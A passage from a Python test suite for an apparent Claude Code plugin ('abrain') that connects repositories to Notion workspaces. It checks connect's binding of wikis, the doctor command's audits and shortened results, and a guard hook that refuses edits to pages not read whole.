        for _run in range(2):
            self.run_connect("--connection %s" % COMPANY, Projects=json.dumps(["https://app.notion.com/p/%s" % project.replace("-", "")]))
            entry = session.load_bindings(self.binding_dir)[0][COMPANY]["agents"][AGENT_OK]
            self.assertEqual(entry["entities"], {"Projects": [checks.normalize_id(project)]})

    def test_connect_dry_run_writes_nothing(self):
        out = self.run_connect("--connection %s --dry-run" % COMPANY)
        self.assertIn("Dry run", out[3])
        self.assertEqual(list(self.binding_dir.iterdir()), [])

    def test_connect_refuses_a_settings_page_of_another_workspace(self):
        self.typed("connect", "--connection %s" % COMPANY)
        self.tool(COMPANY, "notion-get-self", {}, json.dumps({"workspace": {"id": new_id("0b0b")}, "user": {"id": OWNER}}))
        page = new_id("5e5e")
        self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                 "tool_input": {"id": page}, "tool_response": settings_page(settings_for(self.company), page)})
        registry = self.company["databases"]["Agents registry"]["data_source_id"]
        out = self.tool(COMPANY, "notion-query-data-sources", {"data": {"data_source_url": "collection://%s" % registry}}, json.dumps({"results": []}))
        self.assertIn("is not written", out)
        self.assertEqual(list(self.binding_dir.iterdir()), [])


class TestTheWikisInTheBinding(CommandCase):
    """/abrain:connect records the wikis (Delivery & Clients, Direction, HR & Legal, the personal main wiki) and the
    Brain manual's bootstrap page in the binding, from the structure's settings page (never by a title search: a workspace may
    hold a real and a scratch structure, and a title would point the scratch binding at the real wiki). The settings page holds
    them because the admin's /abrain:build-workspace --wiki "<wiki>=<page>" recorded them, each wiki's data source read from
    its fetch, as the company wiki's is (``_wiki_read``)."""

    def setUp(self):
        super().setUp()
        self.delivery, self.delivery_page, self.direction, self.boot = new_id("d1d1"), new_id("d1d2"), new_id("d2d2"), new_id("b0b0")

    def settings(self):
        settings = settings_for(self.company)
        settings = workspace.merge_settings(settings, wikis={"Delivery & Clients": {"page_id": self.delivery_page, "data_source_id": self.delivery},
                                                             "Direction, HR & Legal": {"page_id": self.direction, "data_source_id": None}},
                                            pages={"bootstrap": {"page_id": self.boot}})
        return settings

    def test_the_settings_page_round_trips_the_wikis(self):
        settings = self.settings()
        self.assertEqual(settings["wikis"]["Direction, HR & Legal"], {"page_id": self.direction})  # an empty value is not kept
        more = workspace.merge_settings(settings, wikis={"Direction, HR & Legal": {"data_source_id": new_id("d2d3")}})
        self.assertEqual(more["wikis"]["Direction, HR & Legal"]["page_id"], self.direction)  # merged, not replaced
        self.assertEqual(more["wikis"]["Delivery & Clients"]["data_source_id"], self.delivery)
        text = workspace.settings_markdown(settings)
        self.assertEqual(notionread.parse_settings(text), settings)
        self.assertIn('"Delivery & Clients":{"data_source_id"', text)  # one wiki a line, as databases and pages are
        self.assertIn("Wikis: Delivery & Clients, Direction, HR & Legal (not a wiki yet)", text)

    def test_connect_records_the_wikis_and_the_bootstrap_page(self):
        page = new_id("5e5e")
        self.typed("connect", "--connection %s" % COMPANY)
        self.tool(COMPANY, "notion-get-self", {}, json.dumps({"workspace": {"id": WORKSPACE_ID, "name": "Example"}, "user": {"id": OWNER, "type": "person"}}))
        self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                 "tool_input": {"id": page}, "tool_response": settings_page(self.settings(), page)})
        registry = self.company["databases"]["Agents registry"]["data_source_id"]
        out = self.tool(COMPANY, "notion-query-data-sources", {"data": {"mode": "rows", "data_source_url": "collection://%s" % registry}},
                        json.dumps({"results": [], "has_more": False}))
        self.assertIn("written to", out)
        binding = session.load_bindings(self.binding_dir)[0][COMPANY]
        self.assertEqual(binding["wikis"]["Delivery & Clients"], {"page_id": self.delivery_page, "data_source_id": self.delivery})
        self.assertEqual(binding["wikis"]["Direction, HR & Legal"], {"page_id": self.direction})
        self.assertEqual(binding["wikis"]["Main wiki"], self.company["pages"]["wiki"])  # the company's main wiki is its wiki page
        self.assertEqual(binding["pages"]["bootstrap"], {"page_id": self.boot})
        self.assertIn("Wikis recorded: Main wiki (collection://%s), Delivery & Clients (collection://%s), Direction, HR & Legal (a page, not a wiki yet)" % (
            self.company["pages"]["wiki"]["data_source_id"], self.delivery), out)
        self.assertIn("not recorded: Brain manual", out)
        self.assertIn("the Brain manual's bootstrap page %s" % self.boot, out)
        self.assertIn('/abrain:build-workspace --wiki "<wiki>=<its page>"', out)
        self.assertEqual(workspace.binding_problems(binding, PACKS), [])

    def test_doctor_names_the_wikis_the_binding_lacks(self):
        self.write_binding(self.company)
        out = self.typed("doctor")
        self.assertIn("abrain doctor, %s: the binding records the wikis Main wiki; not Brain manual, Delivery & Clients, Direction, HR & Legal, "
                      "nor the Brain manual's bootstrap page" % COMPANY, out)
        self.assertIn('/abrain:build-workspace --wiki "<wiki>=<its page>"', out)
        full = dict(self.company, wikis={n: {"page_id": new_id("d9d9"), "data_source_id": new_id("d8d8")}
                                         for n in ("Brain manual", "Delivery & Clients", "Direction, HR & Legal")},
                    pages=dict(self.company["pages"], bootstrap={"page_id": self.boot}))
        self.write_binding(full)
        out = self.typed("doctor")
        self.assertIn("the binding records every wiki of the pack and the Brain manual's bootstrap page", out)
        # A settings page that records a wiki or a bootstrap page the binding lacks makes the binding stale.
        page = new_id("5e5e")
        out = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                       "tool_input": {"id": page}, "tool_response": settings_page(self.settings(), page)})
        self.assertIn("the binding is stale, /abrain:connect rebuilds it", out)
        self.assertIn("the wiki Delivery & Clients", out)
        self.assertNotIn("the bootstrap page", out.split("Settings that differ", 1)[1].split("\n", 1)[0])  # the same page on both sides

    def test_the_personal_main_wiki(self):
        """The personal main wiki: the personal pack ties it to no page of its own (its wiki is the person's
        existing one), so --wiki records it, connect binds it, and a page made by its data source through the personal connection
        is a wiki page, held to its sources."""
        resolved = workspace.resolved_pack("personal", workspace.default_modules("personal", PACKS), PACKS)
        page, ds = new_id("e7e7"), new_id("e8e8")
        wikis, _bootstrap, problems = runs._wikis(["Main wiki=%s" % page, "Delivery & Clients=%s" % page], resolved)
        self.assertEqual(wikis, {"Main wiki": checks.normalize_id(page)})
        self.assertIn("no wiki of the personal pack", "; ".join(problems))        # Delivery & Clients is a root of its main wiki there
        personal = personal_binding(perimeter=PERIMETER)
        settings = workspace.merge_settings(settings_for(personal), wikis={"Main wiki": {"page_id": page, "data_source_id": ds}})
        binding = workspace.binding_wikis(workspace.compose_binding(PERSONAL, settings, {"user_id": OWNER}, {}, new_id("5e5e")), PACKS)
        self.assertEqual(binding["wikis"], {"Main wiki": {"page_id": page, "data_source_id": ds}})
        self.assertIn("Wikis recorded: Brain manual", workspace.wiki_summary(dict(binding, wikis=dict(binding["wikis"], **{"Brain manual": {"page_id": page}})), resolved))
        tool = {"parent": {"type": "data_source_id", "data_source_id": ds}, "pages": [{"properties": {"title": "Taxes"}, "content": "No sources."}]}
        verdict = checks.check_tool_call("mcp__%s__notion-create-pages" % PERSONAL, tool, {PERSONAL: binding}, PACKS, {})
        self.assertEqual(verdict.outcome, checks.DENY)
        self.assertIn("wiki-sources", verdict.checks)
        tool["pages"][0]["content"] = "The tax return is filed in May.\n## Sources\n- https://example.org/tax-notice\nWritten by: Agent"
        self.assertEqual(checks.check_tool_call("mcp__%s__notion-create-pages" % PERSONAL, tool, {PERSONAL: binding}, PACKS, {}).outcome, checks.ALLOW)

    def test_build_workspace_takes_the_wikis_to_record(self):
        resolved = workspace.resolved_pack("company", workspace.default_modules("company", PACKS), PACKS)
        given = ["Delivery & Clients=%s" % self.delivery_page, "bootstrap=https://app.notion.com/p/%s" % self.boot.replace("-", ""),
                 "direction, hr & legal=%s" % self.direction]
        wikis, bootstrap, problems = runs._wikis(given, resolved)
        self.assertEqual(problems, [])
        self.assertEqual(wikis, {"Delivery & Clients": checks.normalize_id(self.delivery_page), "Direction, HR & Legal": checks.normalize_id(self.direction)})
        self.assertEqual(bootstrap, checks.normalize_id(self.boot))
        for value, words in (("Tech & AI=%s" % self.direction, "is not created by the company pack"),
                             ("Main wiki=%s" % self.direction, "is the wiki page the build makes"),
                             ("Nowhere=%s" % self.direction, "no wiki of the company pack"),
                             ("Delivery & Clients=", "needs the page's URL or id")):
            with self.subTest(value):
                self.assertIn(words, "; ".join(runs._wikis([value], resolved)[2]))
        opts, errors = runs.parse_args("build-workspace", '--pack company --connection x --parent p --wiki "Delivery & Clients=%s" --wiki "bootstrap=%s"' % (
            self.delivery_page, self.boot))
        self.assertEqual(errors, [])
        self.assertEqual(len(opts["wiki"]), 2)
        out = self.typed("build-workspace", '--pack company --connection %s --parent %s --perimeter "%s" --wiki "Nowhere=%s"' % (
            COMPANY, new_id("9f9f"), PERIMETER, self.direction))
        self.assertIn("Nothing was read or written", out)


class TestDoctorGivesAComparedResultBackShort(CommandCase):
    """During /abrain:doctor, a result its note covers whole comes back short through ``updatedToolOutput``: what was compared, what
    was not, what comes next. The same call sent again, a result the note does not cover, and any failure leave the result whole."""

    def setUp(self):
        super().setUp()
        self.write_binding(self.company)
        self.typed("doctor")
        self.calls = 0

    def answer(self, tool, tool_input, response, env=None, **over):
        """The hook's whole answer to one Notion call: (its note, what takes the result's place)."""
        self.calls += 1
        payload = dict({"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__%s" % (COMPANY, tool), "tool_input": tool_input, "tool_response": response,
                        "tool_use_id": "toolu_%d" % self.calls, "session_id": self.session_id, "cwd": str(self.project)}, **over)
        proc = hookrun.run(HOOKS / "command.py", json.dumps(payload), dict(self.env(), **(env or {})))
        self.assertEqual(proc.returncode, 0, proc.stderr)
        said = json.loads(proc.stdout)["hookSpecificOutput"] if proc.stdout.strip() else {}
        return said.get("additionalContext", ""), said.get("updatedToolOutput")

    def database(self, name="Meetings"):
        entry = self.company["databases"][name]
        resolved = workspace.resolved_pack("company", self.company["modules"], PACKS)
        schema = live_schema(resolved["databases"][name], self.company["databases"], self.company["pages"])
        views = [{"id": v} for v in workspace.view_list(entry.get("view_ids"))]
        return {"id": entry["database_id"]}, fake_notion_mcp.database_text(entry["database_id"], entry["data_source_id"], name, schema, views=views)

    def rows(self, count, **over):
        meetings = self.company["databases"]["Meetings"]["data_source_id"]
        rows = [{"id": new_id("7%03d" % n), "url": "https://app.notion.com/p/" + new_id("7%03d" % n).replace("-", ""),
                 "Title": "Weekly call %d" % n, "Date": "2026-12-01", "Notes": "What was said. " * 20} for n in range(count)]
        return {"data": {"mode": "rows", "data_source_url": "collection://%s" % meetings, "limit": 100}}, json.dumps(dict({"results": rows, "has_more": False}, **over))

    def test_a_database_compared_whole(self):
        given, text = self.database()
        note, short = self.answer("notion-fetch", given, as_mcp(text))
        self.assertIn("abrain doctor, %s, Meetings: the live database matches the pack." % COMPANY, note)
        self.assertEqual([b["type"] for b in short], ["text"])                          # the shape the result came in
        said = short[0]["text"]
        for words in ("{:,} characters".format(len(text)), "Its note holds the findings, with their counts", "Compared: its properties with the pack's, its list of views",
                      "Not covered: its views' own settings", "Next: ", "The same call sent again returns the whole result"):
            self.assertIn(words, said)
        self.assertLess(len(said), 700)
        again, whole = self.answer("notion-fetch", given, as_mcp(text))
        self.assertEqual((again, whole), (note, None))                                   # asked for again: whole, its note again
        self.assertIsNone(self.answer("notion-fetch", given, as_mcp(text))[1])

    def test_a_result_that_came_as_a_text_goes_back_as_one(self):
        given, text = self.database()
        self.assertIsInstance(self.answer("notion-fetch", given, text)[1], str)

    def test_the_rows_audited(self):
        given, text = self.rows(20, has_more=True, next_cursor="c2")
        note, short = self.answer("notion-query-data-sources", given, as_mcp(text))
        self.assertIn("20 row(s) read, the first ones only", note)
        self.assertIn("each of the 20 rows for its required fields", short[0]["text"])
        self.assertIn("has_more is true, only the first ones were read", short[0]["text"])

    def test_rows_whose_findings_the_note_cuts_stay_whole(self):
        given, text = self.rows(30)
        note, short = self.answer("notion-query-data-sources", given, as_mcp(text))
        self.assertRegex(note, r"- 30 missing a required field")
        self.assertIsNone(short)

    def test_a_sampled_row_alone(self):
        given, text = self.rows(20)
        self.answer("notion-query-data-sources", given, as_mcp(text))
        meetings = self.company["databases"]["Meetings"]
        row = lambda page: fake_notion_mcp.row_text(page, {"data_source_id": meetings["data_source_id"], "database": "Meetings", "database_id": meetings["database_id"],  # noqa: E731
                                                           "title": "Weekly call", "content": "What was said. " * 200, "properties": {"Title": "Weekly call"}})
        note = self.answer("notion-query-data-sources", {"data": dict(given["data"], limit=50)}, as_mcp(text))[0]
        named = re.search(r"notion-fetch ([0-9a-f-]{36})", note).group(1)
        note, short = self.answer("notion-fetch", {"id": named}, as_mcp(row(named)))
        self.assertIn("have no icon", note)
        self.assertIn("Compared: whether this row has an icon. Not covered: its properties and its text.", short[0]["text"])
        other = new_id("7e7e")                                                             # fetched for another reason
        self.assertIsNone(self.answer("notion-fetch", {"id": other}, as_mcp(row(other)))[1])

    def test_what_the_note_does_not_cover_stays_whole(self):
        given, text = self.database()
        with self.subTest("a database the binding does not name"):
            other = fake_notion_mcp.database_text(new_id("7f7f"), new_id("7f80"), "Elsewhere", {"Name": {"type": "title"}}, views=[{"id": new_id("7f81"), "name": "x" * 3000}])
            self.assertIsNone(self.answer("notion-fetch", {"id": new_id("7f7f")}, as_mcp(other))[1])
        with self.subTest("a short result"):
            self.assertIsNone(self.answer("notion-query-data-sources", *[(q, as_mcp(t)) for q, t in [self.rows(1)]][0])[1])
        with self.subTest("a result the model is given as a file"):
            self.assertIsNone(self.answer("notion-fetch", given, as_mcp(text + " " * 51000))[1])
        with self.subTest("no id of the call"):
            self.assertIsNone(self.answer("notion-fetch", given, as_mcp(text), tool_use_id=None)[1])
        with self.subTest("the switch"):
            self.assertIsNone(self.answer("notion-fetch", given, as_mcp(text), env={"ABRAIN_WHOLE_RESULTS": "on"})[1])
        with self.subTest("what waits for a person"):
            decisions = self.company["databases"]["Decisions"]["data_source_id"]
            query = {"data": {"mode": "rows", "data_source_url": "collection://%s" % decisions, "limit": 100, "filter": {"type": "group", "operator": "and", "filters": [
                {"type": "property", "property": "Status", "propertyType": "select", "operator": "enum_is", "value": {"type": "exact", "value": "Proposed"}}]}}}
            waiting = json.dumps({"results": [{"id": new_id("7a%02d" % n), "Title": "A decision %d, %s" % (n, "x" * 60), "Date": "2026-12-01"} for n in range(30)], "has_more": False})
            note, short = self.answer("notion-query-data-sources", query, as_mcp(waiting))
            self.assertIn("30", note)
            self.assertIsNone(short)

    def test_outside_a_doctors_run_nothing_is_shortened(self):
        given, text = self.database()
        self.typed("connect")
        self.assertIsNone(self.answer("notion-fetch", given, as_mcp(text))[1])

    def test_the_guard_counts_it_as_not_read_until_another_fetch(self):
        """The hooks that record what a session read still see the whole result; the model did not, so an edit asks for a fetch."""
        entry = self.company["databases"]["Meetings"]
        given, rows = self.rows(20)
        named = re.search(r"notion-fetch ([0-9a-f-]{36})", self.answer("notion-query-data-sources", given, as_mcp(rows))[0]).group(1)
        text = fake_notion_mcp.row_text(named, {"data_source_id": entry["data_source_id"], "database": "Meetings", "database_id": entry["database_id"],
                                                "title": "Weekly call", "content": "What was said. " * 200, "properties": {"Title": "Weekly call"}})

        def both(call, first):
            """Claude Code runs the hooks of one call at the same time: either may record first."""
            payload = {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY, "tool_input": {"id": named}, "tool_response": as_mcp(text), "tool_use_id": call}
            for script in (("observe.py", "command.py") if first == "observe" else ("command.py", "observe.py")):
                self.hook(script, payload)
            return session.stub_of(self.session_id, COMPANY, named, self.env())
        for first in ("observe", "command"):
            with self.subTest(first):
                self.typed("doctor")
                self.answer("notion-query-data-sources", given, as_mcp(rows))
                self.assertEqual(both("toolu_%s_1" % first, first)["wording"], "shortened")
                self.assertEqual(session.known_row(self.session_id, COMPANY, named, self.env())["properties"].get("Title"), "Weekly call")
                self.assertIsNone(both("toolu_%s_2" % first, first))                          # the same call again: shown whole
        self.typed("doctor")
        self.answer("notion-query-data-sources", given, as_mcp(rows))
        both("toolu_last", "observe")
        edit = {"page_id": named, "command": "update_content", "content_updates": [{"old_str": "What was said.", "new_str": "What was agreed."}]}
        session.set_marker(self.session_id, checks.WRITE_MARKER, "test", self.env())
        proc = hookrun.run(HOOKS / "guard.py", json.dumps({"hook_event_name": "PreToolUse", "tool_name": "mcp__%s__notion-update-page" % COMPANY, "tool_input": edit,
                                                           "session_id": self.session_id, "cwd": str(self.project)}), self.env())
        said = json.loads(proc.stdout)["hookSpecificOutput"]
        self.assertEqual(said["permissionDecision"], "deny")
        self.assertIn("Fetch it again, which returns it whole", said["permissionDecisionReason"])

    def test_a_database_given_back_short_is_not_one_the_session_read(self):
        given, text = self.database()
        payload = {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY, "tool_input": given, "tool_response": as_mcp(text)}
        for call, read in (("toolu_a", False), ("toolu_b", True)):
            for script in ("command.py", "observe.py"):
                self.hook(script, dict(payload, tool_use_id=call))
            self.assertEqual(session.database_read(self.session_id, COMPANY, given["id"], self.env()), read)


class TestDoctor(CommandCase):
    def setUp(self):
        super().setUp()
        self.write_binding(self.company)

    def test_check_reports_local_state_and_drift(self):
        out = self.typed("doctor")
        self.assertIn("Doctor writes nothing", out)
        memories = self.company["databases"][ARCHIVE]
        self.assertIn("notion-fetch %s (%s: schema, views)" % (memories["database_id"], ARCHIVE), out)
        self.assertNotIn(PERSONAL, out)  # no connection is named by the plugin: only what is bound here
        resolved = workspace.resolved_pack("company", self.company["modules"], PACKS)
        schema = live_schema(resolved["databases"][ARCHIVE], self.company["databases"], self.company["pages"])
        del schema["Imported confidence"]  # packs 3.0.6: the archive's Confidence, under its present name
        ds = memories["data_source_id"]
        view = new_id("7c7c")
        out = self.tool(COMPANY, "notion-fetch", {"id": memories["database_id"]},
                        fake_notion_mcp.database_text(memories["database_id"], ds, ARCHIVE, schema, views=[{"id": view}]))
        self.assertIn("Imported confidence (select) is missing", out)  # the schema, read from the database's own result
        self.assertIn("1 view(s) the binding does not list: view://%s" % view, out)
        clean = live_schema(resolved["databases"]["Meetings"], self.company["databases"], self.company["pages"])
        ds = self.company["databases"]["Meetings"]["data_source_id"]
        out = self.tool(COMPANY, "notion-fetch", {"id": "collection://%s" % ds}, fake_notion_mcp.data_source_text(ds, "Meetings", clean))
        self.assertIn("matches the pack", out)
        self.assertEqual(sorted(p.name for p in self.binding_dir.iterdir()), [COMPANY + ".json"])

    def test_check_names_a_retired_module_and_automatic_memory(self):
        """A binding built with 2.3.0 still names agent-memory and routines: the guard judges as before, and /abrain:doctor
        names them; a repository whose settings leave automatic memory on is named, whatever the abrain lines say."""
        self.write_binding(dict(self.company, modules=["crm", "content", "wiki", "agent-memory", "routines"]))
        self.git_repo("git@github.com:example-org/some-repo.git")
        out = self.typed("doctor")
        for name in ("agent-memory", "routines"):
            self.assertIn("the settings page names the module %s, which the company pack %s has retired" % (name, PACKS["company"]["version"]), out)
        self.assertIn(".claude/settings.json does not turn Claude Code's automatic memory off (autoMemoryEnabled false): /abrain:setup writes it", out)
        (self.project / ".claude").mkdir()
        (self.project / ".claude" / "settings.json").write_text('{"autoMemoryEnabled": false}', encoding="utf-8")
        self.assertNotIn("automatic memory off", self.typed("doctor"))

    def test_the_agents_rights_and_an_old_copy_of_them(self):
        ident = self.repository()
        entry = {"enabled": True, "may_write": ["Tasks"], "page_id": new_id("ab40")}
        self.write_binding(dict(self.company, agents={ident: entry}))
        self.assertIn("it writes alone: what its May write allows (nobody chose its rights)", self.typed("doctor"))
        held = {"alone": "projects", "pages": {checks.normalize_id(new_id("6b63")): "Booking"}, "fields": [], "chosen": "2026-01-01T00:00:00Z"}
        self.write_binding(dict(self.company, agents={ident: dict(entry, rights=held)}))
        self.assertIn("it writes alone: the memory of Booking.", self.typed("doctor"))
        text = workspace.place_block("# some-repo\n", workspace.abrain_block("company", ident, []), "2026-02-01T00:00:00Z")[0]
        (self.project / "CLAUDE.md").write_text(text, encoding="utf-8")
        self.assertIn("a person types /abrain:connect here", self.typed("doctor"))

    def repository(self, *entities, text=None, origin="git@github.com:example-org/some-repo.git"):
        self.git_repo(origin)
        ident = session.agent_id_for(origin)
        if text is None:
            text = workspace.place_block("# some-repo\n", workspace.abrain_block("company", ident, list(entities)))[0]
        (self.project / "CLAUDE.md").write_text(text, encoding="utf-8")
        return ident

    def section(self, out):
        """The doctor's repository section: its lines, before the reads."""
        return out.split("Reads through", 1)[0]

    def test_the_repository_section_for_an_agent(self):
        """The markers, the file Claude reads, the agent id against the origin, the registry row and Enabled, each entity line
        against the alias table, the settings keys (GBrain's wiring check, https://github.com/garrytan/gbrain/blob/555ccfb/docs/guides/setup.md?plain=1#L343-L344)."""
        import reflex
        same, renamed, gone = new_id("6d01"), new_id("6d02"), new_id("6d03")
        link = lambda p: "https://app.notion.com/p/%s" % p.replace("-", "")  # noqa: E731
        ident = self.repository({"database": "Projects", "title": "Website", "url": link(same)},
                                {"database": "Organizations", "title": "Marlow", "url": link(renamed)},
                                {"database": "People", "title": "Ines", "url": link(gone)})
        out = self.section(self.typed("doctor"))
        self.assertIn("- CLAUDE.md holds the abrain lines, format 2, both markers.", out)
        self.assertIn("- This folder's agent: %s, which its lines name and its origin gives; registered in no binding of this machine" % ident, out)
        self.assertIn("The alias table of %s is not built" % COMPANY, out)  # not "absent": no table to compare with
        for database, pages in (("Projects", {same: "Website"}), ("Organizations", {renamed: "Marlow Bakery"}), ("People", {})):
            path = reflex.table_file(self.state_dir, COMPANY, database)
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(json.dumps({"connection": COMPANY, "database": database, "at": time.strftime("%Y-%m-%dT%H:%M:%S%z"), "pages": {checks.normalize_id(p): {"name": n, "aliases": []} for p, n in pages.items()}}), encoding="utf-8")
        self.write_binding(dict(self.company, agents={ident: {"enabled": False, "may_write": ["Tasks"], "page_id": new_id("ab20")}}))
        out = self.section(self.typed("doctor"))
        self.assertIn("its registry row in %s is not Enabled: the guard refuses its writes" % COMPANY, out)
        self.assertIn("« Marlow » (Organizations): its page is now titled « Marlow Bakery »: /abrain:setup run again refreshes the line", out)
        self.assertIn("« Ines » (People): absent from the alias table of %s" % COMPANY, out)
        self.assertNotIn("« Website »", out)
        self.assertIn(".claude/settings.json does not turn Claude Code's automatic memory off", out)

    def test_the_repository_section_for_a_persons_folder_and_damage(self):
        """A folder with an origin and no lines is its person's; damaged markers are named; a format-1 block too."""
        self.git_repo("git@github.com:example-org/mine.git")
        out = self.section(self.typed("doctor"))
        self.assertIn("- This folder is its person's: no abrain lines name an agent here", out)
        self.assertIn("its origin gives %s" % session.agent_id_for("git@github.com:example-org/mine.git"), out)
        (self.project / "CLAUDE.md").write_text("# R\n%s\n" % workspace.MARK_END, encoding="utf-8")
        self.assertIn("damaged markers (an end marker without its start)", self.section(self.typed("doctor")))
        old = ("%s\n## Knowledge\n- This repository belongs to the company workspace (connection %s).\n- Agent id %s.\n%s\n" % (
            workspace.MARK_START, COMPANY, session.agent_id_for("git@github.com:example-org/mine.git"), workspace.MARK_END))
        (self.project / "CLAUDE.md").write_text(old, encoding="utf-8")
        self.assertIn("format 1", self.section(self.typed("doctor")))
        (self.project / "CLAUDE.md").write_text(old.replace(session.agent_id_for("git@github.com:example-org/mine.git"), "abr-0badc0de"), encoding="utf-8")
        out = self.section(self.typed("doctor"))
        self.assertIn("- The abrain lines name abr-0badc0de, another repository's id; the origin gives %s" % session.agent_id_for(
            "git@github.com:example-org/mine.git"), out)  # a fork, a copy, or a repository renamed

    def test_the_repository_section_names_an_unread_file_and_the_settings(self):
        """An AGENTS.md Claude does not read; enabledPlugins when the marketplace is known; disableClaudeAiConnectors true in a
        settings file of this repository (https://code.claude.com/docs/en/settings-reference#disableclaudeaiconnectors)."""
        self.write_binding(dict(self.company, marketplace="team-tools"))
        ident = session.agent_id_for("git@github.com:example-org/some-repo.git")
        self.git_repo("git@github.com:example-org/some-repo.git")
        (self.project / "AGENTS.md").write_text(workspace.place_block("# R\n", workspace.abrain_block("company", ident))[0], encoding="utf-8")
        (self.project / "CLAUDE.local.md").write_text("# mine\n", encoding="utf-8")
        (self.project / ".claude").mkdir()
        (self.project / ".claude" / "settings.json").write_text(json.dumps({"autoMemoryEnabled": False, "disableClaudeAiConnectors": True}), encoding="utf-8")
        out = self.section(self.typed("doctor"))
        self.assertIn("Claude does not read AGENTS.md", out)
        self.assertIn(".claude/settings.json does not enable abrain@team-tools (enabledPlugins)", out)
        self.assertNotIn("extraKnownMarketplaces", out)  # no command writes it: no line without a fix
        self.assertIn(".claude/settings.json sets disableClaudeAiConnectors true: claude.ai connectors are off in this repository", out)
        self.assertNotIn("automatic memory off", out)

    def test_check_reports_a_stale_binding(self):
        self.typed("doctor", "--dry-run")
        settings = settings_for(self.company)
        settings["databases"]["Tasks"] = {"database_id": new_id("1111"), "data_source_id": new_id("2222")}
        page = new_id("5e5e")
        out = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                       "tool_input": {"id": page}, "tool_response": settings_page(settings, page)})
        self.assertIn("stale", out)
        self.assertIn("Tasks", out)

    def test_check_audits_rows(self):
        self.typed("doctor")
        ds = self.company["databases"][ARCHIVE]["data_source_id"]
        rows = [dict(memory(**{"date:Date:start": None}), url="https://app.notion.com/p/%s" % new_id("4a4a").replace("-", ""))]
        out = self.tool(COMPANY, "notion-query-data-sources", {"data": {"mode": "rows", "data_source_url": "collection://%s" % ds}},
                        json.dumps({"results": rows, "has_more": False}))
        self.assertIn("missing a required field", out)

    def test_check_names_the_sources_with_no_original(self):
        self.typed("doctor")
        ds = self.company["databases"]["Sources"]["data_source_id"]
        rows = [dict({"Title": title, "Channel": channel}, **more, url="https://app.notion.com/p/%s" % new_id(n).replace("-", ""))
                for n, title, channel, more in (("5a01", "Mail about the quote", "Mail", {}), ("5a02", "Claude conversation", "Chat", {}),
                                                ("5a03", "Old mail", "Mail", {"Written by": "Import"}),
                                                ("5a04", "Linked mail", "Mail", {"Original link": "https://mail.example.com/1"}))]
        out = self.tool(COMPANY, "notion-query-data-sources", {"data": {"mode": "rows", "data_source_url": "collection://%s" % ds}},
                        json.dumps({"results": rows, "has_more": False}))
        line = next(l for l in out.splitlines() if "no Original link" in l)
        self.assertIn("- 1 with no Original link", line)
        self.assertIn("Mail about the quote", line)

    # -- what waits for a person, and what grew old (lib/review.py)
    def queries(self):
        """The queries the note of notion-get-self gives, by database, read from the note's own words."""
        self.typed("doctor")
        me = json.dumps({"workspace": {"id": self.company["workspace_id"], "name": "x"}, "user": {"type": "person", "id": self.company["bound_user_id"], "name": "x"}})
        out = self.tool(COMPANY, "notion-get-self", {}, me)
        self.assertIn("what waits for a person", out)
        found, decoder = [], json.JSONDecoder()
        at = out.find('{"mode"')
        while at >= 0:
            data, end = decoder.raw_decode(out, at)
            found.append(data)
            at = out.find('{"mode"', end)
        names = {"collection://%s" % workspace.dashed(e["data_source_id"]): n for n, e in self.company["databases"].items()}
        # A register asked twice (its rows no page carries, then those that wait) keeps the second under its name.
        carried = lambda q: "Compiled?" in json.dumps(q.get("filter")) and names.get(q["data_source_url"]) != ARCHIVE  # noqa: E731
        return {names.get(q["data_source_url"], q["data_source_url"]) + (" not compiled" if carried(q) else ""): q for q in found}

    def ask(self, data, *rows, more=False):
        results = [dict(props, url="https://app.notion.com/p/%s" % page.replace("-", "")) for page, props in rows]
        return self.tool(COMPANY, "notion-query-data-sources", {"data": data}, json.dumps({"results": results, "has_more": more}))

    def test_doctor_names_the_decisions_that_wait(self):
        asked, decision = self.queries()["Decisions"], new_id("1e56")
        self.assertEqual(asked["filter"]["filters"][0]["value"]["value"], "Proposed")
        out = self.ask(asked, (decision, {"Title": "The shop page opens on 12 January.", "Scope": "This entity"}))
        self.assertIn("1 decision(s) wait for a person's yes", out)
        self.assertIn("« The shop page opens on 12 January. » https://app.notion.com/p/%s" % decision.replace("-", ""), out)
        self.assertNotIn("required field", out)
        self.assertIn("no decision waits", self.ask(asked))

    def test_doctor_names_the_decisions_and_facts_no_page_carries(self):
        """A decision has no timeline row (0.7.0): it says itself whether its page was rewritten. One that cites a timeline row is
        followed through that row, and an import is history."""
        asked, page = self.queries(), new_id("aa0a")
        for register, status in (("Decisions", "Accepted"), ("Facts & Beliefs", "Active")):
            data = asked[register + " not compiled"]
            with self.subTest(register):
                carried = {"Compiled?": "__YES__"}
                for left, props in ((True, {}), (True, {"Evidence": ["x"], "Evidence meeting": ["y"]}), (True, {"Evidence": ["x"], "Evidence sources": ["y"]}),
                                    (False, {"Evidence": ["x"]}), (False, carried), (False, {"Written by": "Import"}), (False, {"Status": "Superseded"})):
                    row = dict({"Status": status, "Written by": "Agent"}, **props)  # a row that rests on an event is not followed by it
                    for query in [data] + ([inbox.accepted_query("0" * 32)] if register == "Decisions" else []):
                        self.assertEqual(fake_notion_mcp.Notion({})._holds(query["filter"], {"properties": row}), left, (props, query))
                title = workspace.resolved_pack("company", self.company["modules"], PACKS)["databases"][register]["title"]
                out = self.ask(data, (new_id("aa0b"), {title: "The shop page opens on 12 January.", "Projects": json.dumps(["https://app.notion.com/p/%s" % page.replace("-", "")])}))
                self.assertIn("1 row(s) not yet carried into a compiled truth, by entity: an entity https://app.notion.com/p/%s (1)" % page.replace("-", ""), out)
                self.assertNotIn("required field", out)
                self.assertIn("every row is carried", self.ask(data))

    def test_a_workspace_not_rebuilt_is_asked_no_field_it_lacks(self):
        self.company["pack_version"] = "3.0.12"
        self.write_binding(self.company)
        asked = self.queries()
        self.assertIn("Decisions", asked)
        self.assertFalse([n for n in asked if n.endswith("not compiled")])

    def test_doctor_names_the_pages_the_timeline_left_behind(self):
